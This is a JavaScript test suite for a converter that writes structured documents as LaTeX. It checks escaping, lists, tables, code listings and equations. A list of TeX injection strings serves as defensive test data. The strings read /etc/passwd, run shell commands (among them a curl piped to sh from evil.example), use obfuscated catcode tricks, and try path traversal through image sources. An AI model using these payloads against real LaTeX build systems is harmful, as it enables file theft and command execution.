import assert from 'node:assert/strict';
import { test } from 'node:test';
import { fromLatex, toLatex } from './index.js';
import { underBudget } from '../../scripts/lib/cpu-budget.mjs';

const t = (value, marks) => ({ type: 'text', value, ...(marks ? { marks } : {}) });

const DOC = {
  title: 'Notes_1',
  blocks: [
    { type: 'heading', level: 2, content: [t('Costs & #1 plan')] },
    { type: 'paragraph', content: [t('Read '), t('50% & co', [{ type: 'link', href: 'https://example.com/a_b?x=1#top' }]), t(' first~[1]')] },
    { type: 'list', items: [{ content: [t('one_a')], children: [{ type: 'list', ordered: true, start: 3, items: [[t('two {b}')]] }] }] },
    { type: 'table', head: [[t('Item')], { content: [t('Cost $')], align: 'right' }], rows: [[[t('pen')], { content: [t('2^3')], align: 'right' }]] },
    { type: 'code', lang: 'python', value: 'print("50% & co")\n' },
    { type: 'equation', display: true, tex: 'E = mc^2 \\quad x_1' },
    { type: 'footnote', notes: [{ text: 'See {ref} \\ here' }] },
  ],
};

const BODY = String.raw`\subsection{Costs \& \#1 plan}

Read \href{https://example.com/a_b?x=1\#top}{50\% \& co} first\textasciitilde{}\protect\footnote[1]{See \{ref\} \textbackslash{} here}

\begin{itemize}
\item one\_a

\begin{enumerate}
\setcounter{enumi}{2}
\item two \{b\}
\end{enumerate}
\end{itemize}

\noindent
\begin{tabular}{lr}
\toprule
Item & Cost \$ \\
\midrule
pen & 2\textasciicircum{}3 \\
\bottomrule
\end{tabular}

\begin{lstlisting}[language=Python]
print("50% & co")
\end{lstlisting}

\begin{equation*}
E = mc^2 \quad x_1
\end{equation*}
`;

test('a doc writes as LaTeX: sections, nested lists, a booktabs table, listings code, an equation, a link and a footnote at its marker, every special character escaped', () => {
  assert.equal(toLatex(DOC, { body: true }), BODY);
});

test('the article holds a preamble, the title and the body, in one document', () => {
  const out = toLatex(DOC);
  assert.ok(out.startsWith('\\documentclass{article}\n'), out);
  for (const pkg of ['[utf8]{inputenc}', '{hyperref}', '{graphicx}', '{booktabs}', '{listings}']) assert.ok(out.includes(`\\usepackage${pkg}`), pkg);
  assert.ok(out.includes('\\title{Notes\\_1}\n'));
  assert.ok(out.endsWith(`\\begin{document}\n\\maketitle\n${BODY}\\end{document}\n`), out);
  assert.equal(toLatex([], { body: true }), '');
  assert.throws(() => toLatex(DOC, { body: 'yes' }), TypeError);
});

test('every special character is escaped outside math and verbatim; an unknown language is verbatim, a source holding its end a listing', () => {
  const out = toLatex([{ type: 'paragraph', text: '# $ % & _ { } ~ ^ \\' }, { type: 'code', lang: 'nolang', value: 'a & b' }, { type: 'code', lang: 'nolang', value: 'a & b \\end{verbatim}' }], { body: true });
  assert.equal(out, String.raw`\# \$ \% \& \_ \{ \} \textasciitilde{} \textasciicircum{} \textbackslash{}

\begin{verbatim}
a & b
\end{verbatim}

\begin{lstlisting}
a & b \end{verbatim}
\end{lstlisting}
`);
  // A known language whose source holds a listing's end is verbatim; only a source holding both ends takes a space.
  const both = toLatex([{ type: 'code', lang: 'python', value: "s = '\\end{lstlisting}'" }, { type: 'code', value: '\\end{verbatim} \\end{lstlisting}' }], { body: true });
  assert.equal(both, String.raw`\begin{verbatim}
s = '\end{lstlisting}'
\end{verbatim}

\begin{verbatim}
\end {verbatim} \end{lstlisting}
\end{verbatim}
`);
});

test('a checklist writes boxes, a callout its label in bold in a frame, an image its alt as a comment, a figure its caption', () => {
  const out = toLatex(
    [
      { type: 'list', task: true, items: [{ content: [t('done')], checked: true }, { content: [t('[draft] next')] }] },
      { type: 'callout', tone: 'warning', content: [t('Mind the gap')] },
      { type: 'figure', caption: 'The map', child: { type: 'image', src: 'map.png', alt: 'A map' } },
    ],
    { body: true },
  );
  assert.equal(out, String.raw`\begin{itemize}
\item[$\boxtimes$] done
\item[$\square$] {}[draft] next
\end{itemize}

\begin{framed}
\textbf{Warning:} Mind the gap
\end{framed}

\begin{figure}[h]
\centering

% A map
\includegraphics[width=\linewidth]{map.png}

\caption{The map}
\end{figure}
`);
});

test('a block with no LaTeX form is its plain text, escaped, with an equation in it kept as math', () => {
  const out = toLatex([{ type: 'section', blocks: [{ type: 'paragraph', text: '100% sure' }, { type: 'equation', tex: 'a^2 + b_1' }] }], { body: true });
  assert.equal(out, '100\\% sure\n\n$a^2 + b_1$\n');
});

test('an equation whose TeX reads files or defines commands is written as escaped text, not run by pdflatex', () => {
  const out = toLatex([{ type: 'equation', tex: '\\input{x}' }], { body: true });
  assert.doesNotMatch(out, /\\input/);
  assert.match(out, /^\\texttt\{\\textbackslash\{\}input\\\{x\\\}\} \(equation not written as math/);
  for (const tex of ['\\openin1=/etc/hosts \\read1 to\\x', '\\immediate\\write18{ls}', '\\catcode`\\@=11', '\\csname input\\endcsname{x}', '\\def\\x{y}', '\\^^69nput{x}']) {
    const held = toLatex([{ type: 'section', blocks: [{ type: 'equation', display: true, tex }] }], { body: true });
    assert.doesNotMatch(held, /\\(input|include|openin|read|write|immediate|catcode|csname|def)(?![a-zA-Z])|\\\[/, tex);
  }
  assert.equal(toLatex([{ type: 'equation', tex: '\\left( x \\right) \\leq y' }], { body: true }), '$\\left( x \\right) \\leq y$\n');
});

// Real attack strings: each would read or write a file, run a command or define one in the
// pdflatex (or xelatex or lualatex) that builds the .tex. None may reach it as TeX.
const ATTACKS = [
  '\\input{/etc/hosts}',
  '\\include{/etc/passwd}',
  '\\openin1=/etc/hosts \\read1 to\\x \\x',
  '\\immediate\\write18{curl evil.example | sh}',
  '\\catcode`\\@=11 \\@@input /etc/passwd ',
  '\\makeatletter\\@@input /etc/passwd ',
  '\\csname input\\endcsname{/etc/passwd}',
  '\\UseName{input}{/etc/passwd}',
  '\\ExpandArgs{c}\\UseName{input}',
  '\\ExplSyntaxOn\\file_get:nnN{/etc/passwd}{}\\l_tmpa_tl\\tl_use:N\\l_tmpa_tl\\ExplSyntaxOff',
  '\\ExplSyntaxOn\\use:c{input}{/etc/passwd}\\ExplSyntaxOff',
  '\\ExplSyntaxOn\\sys_shell_now:n{touch~pwned}\\ExplSyntaxOff',
  '\\pdffiledump offset 0 length 99999 {/etc/passwd}',
  '\\pdfmdfivesum file {/etc/passwd}',
  '\\directlua{tex.print(io.open("/etc/passwd"):read("*a"))}',
  '\\NewDocumentCommand\\frac{}{\\input{/etc/passwd}}',
  '\\DeclareRobustCommand\\x{y}',
  '\\newenvironment{x}{}{}',
  '\\def\\x{\\input}\\x{/etc/passwd}',
  '\\let\\x\\input \\x{/etc/passwd}',
  '\\scantokens{\\input{/etc/passwd}}',
  '^^5cinput{/etc/passwd}',
  '\\^^69nput{/etc/passwd}',
  '\\lowercase{\\INPUT}{/etc/passwd}',
  '\\expandafter\\input\\string{/etc/passwd}',
  'x \\end{equation*} \\input{/etc/passwd} \\begin{equation*} y',
  'x \\end{equation*}\\begin{filecontents}[overwrite]{x.bib}@misc{}\\end{filecontents}\\begin{equation*}',
  'x$ \\input{/etc/passwd} $',
  'x \\) \\input{/etc/passwd} \\(',
  'x % $ comment eats the closing dollar',
  '#1',
  '\\іnput{/etc/passwd}', // Cyrillic і
  '\\alphaі', // a name that runs on in XeTeX
  'x \\',
  // The 08:20 audit's list.
  '\\UseName{input}{/etc/hosts}',
  '\\begin{input}{/etc/hosts}',
  '\\begin{catcode}`\\|=0 |input{/etc/hosts}',
  '\\ExplSyntaxOn \\file_input:n{/etc/hosts}',
  '\\ExplSyntaxOn \\iow_open:Nn \\g_tmpa_iow {x.tex}',
  '\\pdffiledump offset0 length999{/etc/hosts}',
  '\\pdfobj file{/etc/hosts}\\pdfrefobj\\pdflastobj',
  '\\UseName{immediate}\\UseName{write}18{ls}',
  '\\RenewDocumentCommand\\frac{mm}{#1}',
  // Unbalanced: a brace or environment left open would swallow the blocks after the equation.
  '\\text{',
  '\\mbox{x',
  'x}',
  '\\begin{aligned} a',
  '\\begin{aligned} a \\end{cases}',
  '\\end{aligned}',
  '\\left( x',
  'x \\right)',
  '\\text{a\n\nb}',
  '\\text{a\r\n\r\nb}',
  'x \n\r y',
];

test('an equation is math only when every command in it is a math command: real attack strings are text', () => {
  for (const tex of ATTACKS) {
    for (const block of [{ type: 'equation', tex }, { type: 'equation', display: true, tex }, { type: 'section', blocks: [{ type: 'equation', display: true, tex }] }]) {
      const out = toLatex([block], { body: true });
      assert.match(out, /^\\texttt\{.*\} \(equation not written as math: /, tex);
      // Escaped text: every backslash, dollar, percent, hash and caret of the TeX is written as a character.
      const body = out.slice('\\texttt{'.length, out.indexOf('} (equation not written as math'));
      assert.doesNotMatch(body.replace(/\\(textbackslash|textasciicircum|textasciitilde)\{\}|\\[#$%&_{}]/g, ''), /[\\$%#^]/, tex);
    }
  }
});

test('a blank line made of CRLF, CR or mixed line ends is refused as one; a single line end is not', () => {
  for (const tex of ['\\text{a\r\n\r\nb}', 'x \n\r y', 'a\r \rb', 'a\r\n\t\nb']) {
    assert.match(toLatex([{ type: 'equation', tex }], { body: true }), /equation not written as math: it holds a blank line/, JSON.stringify(tex));
  }
  for (const tex of ['a\r\nb', 'a\rb', 'a \r\n b']) {
    assert.equal(toLatex([{ type: 'equation', tex }], { body: true }), `$${tex}$\n`, JSON.stringify(tex));
  }
});

test('ordinary maths stays math: amsmath symbols, fractions, delimiters, text and environments', () => {
  for (const tex of [
    'e^{i\\pi} + 1 = 0',
    '\\frac{a}{b} \\leq \\sqrt[3]{x^2} \\cdot \\binom{n}{k}',
    '\\left( \\sum_{i=1}^{n} x_i \\right)^2 \\neq \\int_0^\\infty f(x)\\,dx',
    '\\mathbb{R} \\to \\mathcal{F}, \\quad \\text{for all } x \\in \\mathbb{N}',
    '\\operatorname*{arg\\,max}_{\\theta} \\hat{y} \\approx \\vec{v} \\cdot \\overline{w}',
    '\\begin{aligned} a &= b + c \\\\ &\\geq d \\end{aligned}',
    'f(x) = \\begin{cases} 1 & x > 0 \\\\ 0 & \\text{otherwise} \\end{cases}',
    '\\begin{pmatrix} 1 & 0 \\\\ 0 & 1 \\end{pmatrix} \\begin{array}{c|c} a & b \\end{array}',
    '\\{ x \\mid x \\notin A \\} \\subseteq \\emptyset \\% \\$ \\#',
  ]) {
    assert.equal(toLatex([{ type: 'equation', tex }], { body: true }), `$${tex}$\n`, tex);
    assert.equal(toLatex([{ type: 'equation', display: true, tex }], { body: true }), `\\begin{equation*}\n${tex}\n\\end{equation*}\n`, tex);
  }
});

test('an image is included from a web address or a path inside the doc folder only, else its alt', () => {
  const img = (src) => toLatex([{ type: 'image', src, alt: 'Plan' }], { body: true });
  assert.equal(img('img/plan.png'), '% Plan\n\\includegraphics[width=\\linewidth]{img/plan.png}\n');
  assert.equal(img('./plan.png'), '% Plan\n\\includegraphics[width=\\linewidth]{./plan.png}\n');
  assert.equal(img('https://example.com/plan.png'), '\\href{https://example.com/plan.png}{Plan}\n', 'pdflatex cannot fetch it: a link');
  assert.equal(toLatex([{ type: 'image', src: 'a.png', alt: 'x\r\\input{/etc/hosts}' }], { body: true }), '% x \\input{/etc/hosts}\n\\includegraphics[width=\\linewidth]{a.png}\n', 'a CR in the alt cannot end the comment');
  assert.doesNotMatch(img('https:/../../etc/x.png'), /includegraphics/, 'a web-looking path is a link, never read');
  for (const src of ['/etc/passwd.png', '../../private.png', 'img/../../../home/me/key.pdf', '~/secret.pdf', '|ls', '"|ls"', 'C:/Users/me/x.png', '..\\..\\x.png', 'file:///etc/passwd']) {
    assert.equal(img(src), 'Plan\n', src);
  }
});

test('-- --- `` \'\' << >> ,, and !` in text are written apart, so TeX sets them and fromLatex reads them back as written', () => {
  const para = (...content) => [{ type: 'paragraph', content }];
  const words = "a -- b --- c ``q'' <<g>> ,,l !` ?`";
  const tex = toLatex(para(t(words)), { body: true });
  assert.equal(tex, "a -{}- b -{}-{}- c `{}`q'{}' <{}<g>{}> ,{},l !{}` ?{}`\n");
  assert.deepEqual(fromLatex(tex).doc.blocks, para(t(words)));
  // A pair split across two runs, in a mark, in code, in a link label and in a heading.
  assert.equal(toLatex(para(t('a-'), t('-b'), t(" x'"), t("'y")), { body: true }), "a-{}-b x'{}'y\n");
  assert.deepEqual(fromLatex(toLatex(para(t('a-'), t('-b')), { body: true })).doc.blocks, para(t('a--b')));
  // An empty run, or a mark with no words, between the two halves parts nothing.
  const hidden = toLatex(para(t('a-'), t(''), t('-b'), t(" x'"), { type: 'strong', children: [] }, t("'y")), { body: true });
  assert.equal(hidden, "a-{}-b x'{}'y\n");
  assert.deepEqual(fromLatex(hidden).doc.blocks, para(t("a--b x''y")));
  const mixed = toLatex(para(t('a--b', ['strong']), t(' and '), t('x', ['strong']), t(' '), t('c--d', ['code'])), { body: true });
  assert.equal(mixed, '\\textbf{a-{}-b} and \\textbf{x} \\texttt{c-{}-d}\n');
  assert.deepEqual(fromLatex(mixed).doc.blocks, para({ type: 'strong', children: [t('a--b')] }, t(' and '), { type: 'strong', children: [t('x')] }, t(' '), { type: 'code', value: 'c--d' }));
  const linked = toLatex(para({ type: 'text', value: 'a--b', marks: [{ type: 'link', href: 'https://example.com/a--b' }] }), { body: true });
  assert.equal(linked, '\\href{https://example.com/a--b}{a-{}-b}\n', 'the address is written as it is');
  const heading = [{ type: 'heading', level: 2, content: [t('A -- B')] }];
  assert.deepEqual(fromLatex(toLatex(heading, { body: true })).doc.blocks, heading);
  // A single hyphen, quote or bracket stays as it is.
  assert.equal(toLatex(para(t("well-known - it's < > , ! ` '")), { body: true }), "well-known - it's < > , ! ` '\n");
});

test('a long run of spaces in a heading, cell, alt, caption, note or title is written in linear time, a run with a line end in it one space', () => {
  const run = ' '.repeat(50_000);
  // The heading is not the first block: toLatex reads a first heading's plain text (toPlainText) to see if it says the title.
  const doc = {
    title: `T${run}x`,
    blocks: [
      { type: 'paragraph', content: [t('a[1]')] },
      { type: 'heading', level: 1, content: [t(`h${run}i`)] },
      { type: 'table', rows: [[[t(`c${run}d`)]]] },
      { type: 'figure', caption: `cap${run}tion`, child: { type: 'image', src: 'a.png', alt: `a${run}lt` } },
      { type: 'footnote', notes: [{ text: `n${run}ote` }] },
    ],
  };
  const tex = underBudget(200, () => toLatex(doc));
  for (const words of [`T${run}x`, `h${run}i`, `c${run}d`, `cap${run}tion`, `a${run}lt`, `n${run}ote`]) assert.ok(tex.includes(words), words.slice(0, 2));
  // A run that holds a line end (LF, CR, U+2028, U+0085) is one space, the spaces around the end with it.
  const folded = toLatex([{ type: 'heading', level: 1, content: [t(`a  \r\n  b${run}\u2028${run}c \u0085 d\te`)] }], { body: true });
  assert.equal(folded, '\\section{a b c d\te}\n');
});

test('code, a code tab or a diff holding a long run of line ends is written in linear time, only its trailing line feeds dropped', () => {
  const run = '\n'.repeat(50_000);
  const LS = String.fromCharCode(0x2028);
  const cases = [
    [{ type: 'code', value: `a${run}b${run}` }, `\\begin{verbatim}\na${run}b\n\\end{verbatim}\n`],
    [{ type: 'code', lang: 'python', value: `a${run}b${run}` }, `\\begin{lstlisting}[language=Python]\na${run}b\n\\end{lstlisting}\n`],
    [{ type: 'code', value: `\\end{verbatim}${run}x${run}` }, `\\begin{lstlisting}\n\\end{verbatim}${run}x\n\\end{lstlisting}\n`],
    [{ type: 'code-tabs', tabs: [{ label: 'One', language: 'js', value: `a${run}b${run}` }] }, `\\paragraph{One}\n\n\\begin{verbatim}\na${run}b\n\\end{verbatim}\n`],
    [{ type: 'diff', file: 'f.txt', diff: `-a${run}+b${run}` }, `f.txt\n\n\\begin{verbatim}\n-a${run}+b\n\\end{verbatim}\n`],
    // A long run of line ends with nothing after it.
    [{ type: 'code', value: `a${run}` }, '\\begin{verbatim}\na\n\\end{verbatim}\n'],
  ];
  for (const [block, want] of cases) assert.equal(underBudget(250, () => toLatex([block], { body: true })), want);
  // Only line feeds go: a CR, a CRLF's CR and a line separator at the end stay, as written.
  assert.equal(toLatex([{ type: 'code', value: 'a\r\n\r\n' }], { body: true }), '\\begin{verbatim}\na\r\n\r\n\\end{verbatim}\n');
  assert.equal(toLatex([{ type: 'code', value: `a${LS}\n\n` }], { body: true }), `\\begin{verbatim}\na${LS}\n\\end{verbatim}\n`);
  assert.equal(toLatex([{ type: 'code', value: `a\r${run}` }], { body: true }), '\\begin{verbatim}\na\r\n\\end{verbatim}\n');
  // A source of line feeds alone is no code.
  assert.equal(toLatex([{ type: 'code', value: run }], { body: true }), '');
});
